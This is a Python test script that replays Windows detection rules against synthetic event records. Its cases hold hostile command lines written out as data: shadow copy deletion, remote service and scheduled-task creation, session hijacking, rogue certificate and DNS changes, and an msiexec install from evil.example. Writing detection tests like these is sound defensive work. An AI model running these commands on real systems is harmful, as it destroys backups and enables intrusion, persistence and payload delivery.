"""Replay Chapter 3 Windows core high-signal detections and extensions."""

import argparse
from pathlib import Path

from advanced_negatives import lib
from windows_correlations import check_cases

SYS = "C:\\Windows\\System32\\"
PS = SYS + r"WindowsPowerShell\v1.0\powershell.exe"

CASES = {
    "proc_creation_win_susp_local_admin_account_added": [
        (
            "guest account activated",
            [{"Image": SYS + "net.exe", "CommandLine": "net.exe user guest /active:yes"}],
            1,
        ),
        (
            "guest account deactivated",
            [{"Image": SYS + "net.exe", "CommandLine": "net.exe user guest /active:no"}],
            0,
        ),
    ],
    "proc_creation_win_susp_shadow_copy_deletion": [
        (
            "vssadmin resize shadowstorage tiny maxsize",
            [
                {
                    "Image": SYS + "vssadmin.exe",
                    "CommandLine": (
                        "vssadmin.exe resize shadowstorage /for=C: /on=C: /maxsize=401MB"
                    ),
                }
            ],
            1,
        ),
        (
            "PowerShell Win32_ShadowCopy Delete",
            [
                {
                    "Image": PS,
                    "CommandLine": (
                        "powershell.exe -c Get-WmiObject Win32_ShadowCopy"
                        " | ForEach-Object { $_.Delete() }"
                    ),
                }
            ],
            1,
        ),
    ],
    "proc_creation_win_lateral_movement_cli": [
        (
            "sc remote service create",
            [
                {
                    "Image": SYS + "sc.exe",
                    "CommandLine": r"sc.exe \\10.0.0.5 create svc binPath= C:\Windows\Temp\a.exe",
                }
            ],
            1,
        ),
        (
            "schtasks remote create",
            [
                {
                    "Image": SYS + "schtasks.exe",
                    "CommandLine": (
                        r"schtasks.exe /s 10.0.0.5 /create /tn Upd /tr cmd.exe /sc once /st 12:00"
                    ),
                }
            ],
            1,
        ),
        (
            "net use ADMIN$ share",
            [
                {
                    "Image": SYS + "net.exe",
                    "CommandLine": r"net.exe use \\10.0.0.5\ADMIN$ /user:CORP\admin pass",
                }
            ],
            1,
        ),
        (
            "PowerShell Invoke-Command remote",
            [
                {
                    "Image": PS,
                    "CommandLine": (
                        "powershell.exe -c Invoke-Command -ComputerName srv01"
                        " -ScriptBlock { whoami }"
                    ),
                }
            ],
            1,
        ),
    ],
    "service_creation_win_kernel_driver_user_writable": [
        (
            "kernel driver from ProgramData",
            [
                {
                    "ServiceName": "EvilDrv",
                    "ServiceType": "kernel mode driver",
                    "ServiceFileName": r"C:\ProgramData\evil.sys",
                }
            ],
            1,
        ),
    ],
    "proc_creation_win_sc_kernel_driver_user_writable": [
        (
            "sc create kernel driver in Temp",
            [
                {
                    "Image": SYS + "sc.exe",
                    "CommandLine": (
                        r"sc.exe create EvilDrv type= kernel binPath= C:\Windows\Temp\evil.sys"
                    ),
                }
            ],
            1,
        ),
    ],
    "proc_creation_win_system_process_wrong_parent": [
        (
            "svchost spawned by cmd.exe",
            [{"Image": SYS + "svchost.exe", "ParentImage": SYS + "cmd.exe"}],
            1,
        ),
        (
            "lsass spawned by explorer.exe",
            [{"Image": SYS + "lsass.exe", "ParentImage": r"C:\Windows\explorer.exe"}],
            1,
        ),
    ],
    "registry_set_win_rdp_enabled": [
        (
            "fDenyTSConnections set to 0",
            [
                {
                    "Image": SYS + "reg.exe",
                    "TargetObject": (
                        r"HKLM\SYSTEM\CurrentControlSet\Control\Terminal Server"
                        r"\fDenyTSConnections"
                    ),
                    "Details": "DWORD (0x00000000)",
                }
            ],
            1,
        ),
    ],
    "proc_creation_win_rdp_firewall_or_tscon_hijack": [
        (
            "netsh opens 3389",
            [
                {
                    "Image": SYS + "netsh.exe",
                    "CommandLine": (
                        "netsh.exe advfirewall firewall add rule name=RDP dir=in"
                        " action=allow protocol=TCP localport=3389"
                    ),
                }
            ],
            1,
        ),
        (
            "tscon session hijack",
            [{"Image": SYS + "tscon.exe", "CommandLine": "tscon.exe 2 /dest:rdp-tcp#0"}],
            1,
        ),
    ],
    "registry_set_win_userinit_mpr_logon_script": [
        (
            "UserInitMprLogonScript set",
            [
                {
                    "Image": SYS + "reg.exe",
                    "TargetObject": r"HKCU\Environment\UserInitMprLogonScript",
                    "Details": r"C:\Users\Public\run.bat",
                }
            ],
            1,
        ),
    ],
    "proc_creation_win_at_job_creation": [
        (
            "at scheduling a command",
            [{"Image": SYS + "at.exe", "CommandLine": r"at.exe 14:30 C:\Windows\Temp\p.exe"}],
            1,
        ),
    ],
    "file_event_win_hosts_file_modified": [
        (
            "PowerShell writing hosts file",
            [{"Image": PS, "TargetFilename": r"C:\Windows\System32\drivers\etc\hosts"}],
            1,
        ),
    ],
    "registry_set_win_office_macro_security_weakened": [
        (
            "reg.exe lowers Word VBAWarnings",
            [
                {
                    "Image": SYS + "reg.exe",
                    "TargetObject": (
                        r"HKCU\Software\Microsoft\Office\16.0\Word\Security\VBAWarnings"
                    ),
                    "Details": "DWORD (0x00000001)",
                }
            ],
            1,
        ),
    ],
    "proc_creation_win_trust_proxy_dns_tampering": [
        (
            "certutil adds root CA",
            [
                {
                    "Image": SYS + "certutil.exe",
                    "CommandLine": r"certutil.exe -addstore -f Root C:\Users\Public\rogue.crt",
                }
            ],
            1,
        ),
        (
            "netsh sets DNS server",
            [
                {
                    "Image": SYS + "netsh.exe",
                    "CommandLine": 'netsh.exe interface ip set dns "Ethernet" static 198.51.100.53',
                }
            ],
            1,
        ),
    ],
    "proc_creation_win_delivery_container_or_remote_msi": [
        (
            "msiexec remote HTTPS install",
            [
                {
                    "Image": SYS + "msiexec.exe",
                    "CommandLine": "msiexec.exe /i https://evil.example/payload.msi /qn",
                }
            ],
            1,
        ),
        (
            "script run from Outlook temp cache",
            [
                {
                    "Image": SYS + "wscript.exe",
                    "CommandLine": (
                        r'wscript.exe "C:\Users\alice\AppData\Local\Microsoft\Windows'
                        r'\INetCache\Content.Outlook\ABC123\inv.vbs"'
                    ),
                }
            ],
            1,
        ),
    ],
    "create_remote_thread_win_hunting_unbacked_start_address": [
        (
            "remote thread with unbacked start address",
            [
                {
                    "SourceImage": r"C:\Users\Public\loader.exe",
                    "SourceProcessId": "4100",
                    "TargetImage": SYS + "notepad.exe",
                    "TargetParentProcessId": "900",
                    "StartAddress": "0x0000024500100000",
                }
            ],
            1,
        ),
    ],
}


def main():
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--engine", required=True, type=Path)
    engine = parser.parse_args().engine.resolve()
    artifacts = {artifact.path.stem: artifact for artifact in lib.load_all_artifacts()}
    for name, cases in CASES.items():
        artifact = artifacts[name]
        negatives = [
            (entry["reason"], [entry["fields"]], 0)
            for entry in artifact.meta["rustinel"]["negatives"]
        ]
        check_cases(engine, artifact, cases + negatives)


if __name__ == "__main__":
    main()
